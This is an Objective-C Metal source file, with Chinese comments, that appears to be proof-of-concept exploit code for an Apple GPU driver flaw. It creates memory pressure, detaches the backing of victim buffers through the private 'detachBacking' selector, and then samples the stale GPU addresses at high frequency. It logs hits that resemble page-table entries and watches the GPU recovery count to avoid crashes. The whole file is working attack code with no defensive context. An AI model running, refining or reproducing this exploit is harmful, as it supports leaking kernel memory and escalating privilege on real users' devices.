// MEM_PRESSURE v10 — 压力 + 竞态一体版 (T8150, 24A437)
// 压力段（v8 配方）达标后，同进程内 arm+detach 8 victims + 高频采样 stale GVA。
// 单 app 单签名（pinned），避免双 app 信任问题。
#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <stdarg.h>
#include <sys/sysctl.h>
#include <mach/mach.h>
#include <time.h>

static FILE* lf;
static void logline(const char* fmt,...){char b[2048];va_list ap;va_start(ap,fmt);vsnprintf(b,sizeof b,fmt,ap);va_end(ap);fprintf(stderr,"%s",b);if(lf){fprintf(lf,"%s",b);fflush(lf);}}
static uint64_t readRecoveryCount(void){
    io_service_t acc=IOServiceGetMatchingService(kIOMainPortDefault,IOServiceMatching("AGXAcceleratorG18P"));
    if(!acc) return 0;
    uint64_t rc=0;
    CFTypeRef ref=IORegistryEntryCreateCFProperty(acc,CFSTR("PerformanceStatistics"),kCFAllocatorDefault,0);
    if(ref&&CFGetTypeID(ref)==CFDictionaryGetTypeID()){
        CFNumberRef n=(CFNumberRef)CFDictionaryGetValue((CFDictionaryRef)ref,CFSTR("recoveryCount"));
        if(n) CFNumberGetValue(n,kCFNumberSInt64Type,&rc);
        CFRelease(ref);
    }
    if(acc) IOObjectRelease(acc);
    return rc;
}
static void getMem(int64_t* freeP,int64_t* compP,int64_t* wireP){
    static mach_port_t h=0; if(!h) h=mach_host_self();
    static vm_statistics64_data_t v; static mach_msg_type_number_t c=HOST_VM_INFO64_COUNT;
    if(host_statistics64(h,HOST_VM_INFO64,(host_info64_t)&v,&c)==KERN_SUCCESS){
        if(freeP)*freeP=v.free_count; if(compP)*compP=v.compressor_page_count;
        if(wireP)*wireP=v.wire_count;
    }
}
static int64_t memLevel(void){int32_t lvl=0;size_t sz=sizeof lvl;sysctlbyname("kern.memorystatus_level",&lvl,&sz,NULL,0);return lvl;}
static int64_t selfFootprint(void){
    task_vm_info_data_t tvi; mach_msg_type_number_t c=TASK_VM_INFO_COUNT;
    if(task_info(mach_task_self(),TASK_VM_INFO,(task_info_t)&tvi,&c)!=KERN_SUCCESS) return -1;
    return (int64_t)(tvi.phys_footprint/16384);
}
static double freeMB(void){int64_t f,c,w;getMem(&f,&c,&w);return f*16384.0/1048576.0;}
static void dump(const char* tag){
    int64_t f,c,w; getMem(&f,&c,&w);
    logline("%s free=%.0fMB comp=%.0fMB wire=%.0fMB lvl=%d fp=%.0fMB\n",
        tag,f*16384.0/1048576.0,c*16384.0/1048576.0,w*16384.0/1048576.0,
        (int)memLevel(),selfFootprint()*16384.0/1048576.0);
}
static id<MTLDevice> gDev;
static id<MTLCommandQueue> gQ;
static id<MTLBuffer> gSrc;
static int fillBuf(id<MTLBuffer> buf){
    id<MTLCommandBuffer> cb=[gQ commandBuffer];
    id<MTLBlitCommandEncoder> be=[cb blitCommandEncoder];
    NSUInteger total=buf.length, off=0, srcLen=gSrc.length;
    while(off<total){NSUInteger chunk=MIN(srcLen,total-off);
        [be copyFromBuffer:gSrc sourceOffset:0 toBuffer:buf destinationOffset:off size:chunk];off+=chunk;}
    [be endEncoding];[cb commit];[cb waitUntilCompleted];
    return (cb.status==MTLCommandBufferStatusCompleted)?0:-1;
}
static id<MTLBuffer> newChunk(void){
    id<MTLBuffer> P=[gDev newBufferWithLength:16<<20 options:MTLResourceStorageModePrivate];
    if(!P) return nil; if(fillBuf(P)!=0) return nil; return P;
}

int main(int argc,char**argv){
    @autoreleasepool{
    NSString* docs=NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,NSUserDomainMask,YES).firstObject;
    lf=fopen([[docs stringByAppendingPathComponent:@"mem_pressure.log"] UTF8String],"w");
    int targetMB=argc>1?atoi(argv[1]):90;
    int lvlFloor=argc>2?atoi(argv[2]):25;
    logline("MEM_PRESSURE v10 begin target=%dMB lvlFloor=%d runid=%ld\n",targetMB,lvlFloor,(long)time(NULL));
    uint64_t rec0=readRecoveryCount();
    dump("P0-baseline");
    gDev=MTLCreateSystemDefaultDevice();
    if(!gDev){logline("no dev\n");fclose(lf);return 1;}
    gQ=[gDev newCommandQueue];
    gSrc=[gDev newBufferWithLength:1<<20 options:MTLResourceStorageModeShared];
    memset(gSrc.contents,0x5A,1<<20);

    // ===== phase 1: pressure ramp =====
    NSMutableArray* hold=[NSMutableArray array];
    int ok=0,reached=0;
    for(int r=0;r<320;r++){
        id<MTLBuffer> P=newChunk();
        if(!P){logline("RAMP FAIL r=%d\n",r);break;}
        ok++;[hold addObject:P];
        if(r%4==3){
            dump("RAMP");
            if(freeMB()<targetMB || memLevel()<lvlFloor){
                logline("RAMP PRESSURE REACHED free=%.0fMB lvl=%d r=%d\n",freeMB(),(int)memLevel(),r+1);
                reached=1;break;
            }
        }
        uint64_t rc=readRecoveryCount();
        if(rc!=rec0){logline("RAMP ABORT recDelta=%lld\n",(long long)(rc-rec0));break;}
    }
    logline("RAMP done ok=%d reached=%d\n",ok,reached);
    dump("RAMP-final");
    if(!reached){logline("NO PRESSURE abort\n");fclose(lf);return 3;}

    // release half the pressure chunks to lower footprint and survive jetsam during sampling
    NSUInteger keep=hold.count/2;
    while(hold.count>keep){ [hold removeLastObject]; }
    usleep(300000);
    logline("TRIM held=%luMB lvl=%d fp=%.0fMB\n",(unsigned long)hold.count*16,(int)memLevel(),selfFootprint()*16384.0/1048576.0);
    dump("TRIM");

    // ===== phase 2: arm + detach victims (MTL4 oracle) =====
    const NSUInteger N=64; const uint32_t CA=0x11110000u;
    NSString* rsrc=@"#include <metal_stdlib>\nusing namespace metal;\n"
      "kernel void rd(device const uint* p[[buffer(0)]],device uint* o[[buffer(1)]],uint g[[thread_position_in_grid]]){o[g]=p[g];}\n";
    NSError* err=nil;
    id<MTLLibrary> lib=[gDev newLibraryWithSource:rsrc options:nil error:&err];
    id<MTLComputePipelineState> pso=[gDev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"rd"] error:&err];
    MTL4CommandQueueDescriptor* qd=[[MTL4CommandQueueDescriptor alloc] init];
    id<MTL4CommandQueue> m4q=[gDev newMTL4CommandQueueWithDescriptor:qd error:&err];
    MTL4CommandAllocatorDescriptor* ald=[[MTL4CommandAllocatorDescriptor alloc] init];
    id<MTL4CommandAllocator> alloc=[gDev newCommandAllocatorWithDescriptor:ald error:&err];
    MTL4ArgumentTableDescriptor* ad=[[MTL4ArgumentTableDescriptor alloc] init];
    ad.maxBufferBindCount=4;
    id<MTL4ArgumentTable> at=[gDev newArgumentTableWithDescriptor:ad error:&err];
    id<MTLBuffer> out=[gDev newBufferWithLength:N*4 options:MTLResourceStorageModeShared];
    MTLGPUAddress outG=[out gpuAddress];
    #define FIRE2(addr) do{ \
        [at setAddress:(addr) atIndex:0]; [at setAddress:outG atIndex:1]; \
        memset(out.contents,0,N*4); \
        id<MTL4CommandBuffer> cb2=[gDev newCommandBuffer]; \
        [cb2 beginCommandBufferWithAllocator:alloc]; \
        { id<MTL4ComputeCommandEncoder> en2=[cb2 computeCommandEncoder]; \
          [en2 setComputePipelineState:pso]; [en2 setArgumentTable:at]; \
          [en2 dispatchThreads:MTLSizeMake(N,1,1) threadsPerThreadgroup:MTLSizeMake(N,1,1)]; \
          [en2 endEncoding]; } \
        [cb2 endCommandBuffer]; [m4q commit:&cb2 count:1 options:nil]; \
        for(int w=0;w<5000;w++){ if(((volatile uint32_t*)out.contents)[0]!=0) break; usleep(10);} \
        usleep(200); \
    }while(0)
    id<MTLBuffer> vics[8]; MTLGPUAddress vG[8]; int vDet[8]; int detachDone=0;
    for(int i=0;i<8;i++){
        void* mem=malloc(N*4);
        for(NSUInteger q=0;q<N;q++)((uint32_t*)mem)[q]=CA|(q&0xff);
        vics[i]=[gDev newBufferWithBytesNoCopy:mem length:N*4 options:MTLResourceStorageModeShared deallocator:^(void*p,size_t l){free(p);(void)l;}];
        vG[i]=[vics[i] gpuAddress]; vDet[i]=0;
        {id<MTLCommandBuffer> cb=[gQ commandBuffer];
         id<MTLComputeCommandEncoder> te=[cb computeCommandEncoder];
         [te setComputePipelineState:pso];[te setBuffer:vics[i] offset:0 atIndex:0];
         [te setBuffer:out offset:0 atIndex:1];
         [te dispatchThreads:MTLSizeMake(N,1,1) threadsPerThreadgroup:MTLSizeMake(N,1,1)];
         [te endEncoding];[cb commit];[cb waitUntilCompleted];}
        FIRE2(vG[i]);
        if(((uint32_t*)out.contents)[0]==(CA|0)){
            SEL dbs=NSSelectorFromString(@"detachBacking");
            [vics[i] performSelector:dbs];
            vDet[i]=1;detachDone++;
            logline("ARM vic%d detached va=%#llx lvl=%d\n",i,(unsigned long long)vG[i],(int)memLevel());
        } else {logline("ARM vic%d GATE FAIL w0=%08x\n",i,((uint32_t*)out.contents)[0]);vics[i]=nil;}
    }
    logline("ARM done detach=%d\n",detachDone);

    // ===== phase 3: high-freq sample under pressure =====
    int pteHits=0,otherHits=0,zeroSeen=0,magicSeen=0,mixed=0;
    for(int r=0;r<600;r++){
        for(int i=0;i<8;i++){
            if(!vDet[i]) continue;
            FIRE2(vG[i]);
            uint32_t* dp=(uint32_t*)out.contents;
            int mh=0,zh=0,ph=0,oh=0;
            for(NSUInteger q=0;q<N;q++){uint32_t v=dp[q];
                if(v==(CA|q))mh++; else if(v==0)zh++;
                else {oh++; if((v&0x3)==3 && (v&0x300)!=0) ph++;}}
            if(mh==(int)N)magicSeen++;
            else if(zh==(int)N)zeroSeen++;
            else {mixed++;otherHits++; if(ph>0){pteHits++;
                logline("★ PTE r=%d vic%d m=%d z=%d pt=%d o=%d w0=%08x w1=%08x w2=%08x w3=%08x\n",r,i,mh,zh,ph,oh,dp[0],dp[1],dp[2],dp[3]);}}
        }
        if(r%30==29) logline("SAMPLE r=%d lvl=%d free=%.0fMB pte=%d mixed=%d zero=%d magic=%d\n",r,(int)memLevel(),freeMB(),pteHits,mixed,zeroSeen,magicSeen);
        uint64_t rc=readRecoveryCount();
        if(rc!=rec0){logline("SAMPLE ABORT recDelta=%lld r=%d\n",(long long)(rc-rec0),r);break;}
        usleep(5000);
    }
    logline("RESULT magic=%d zero=%d mixed=%d pte=%d other=%d\n",magicSeen,zeroSeen,mixed,pteHits,otherHits);
    dump("FINAL");
    uint64_t recZ=readRecoveryCount();
    logline("FINAL recovery=%llu delta=%lld\n",(unsigned long long)recZ,(long long)(recZ-rec0));
    fclose(lf);
    return 0;
    }}
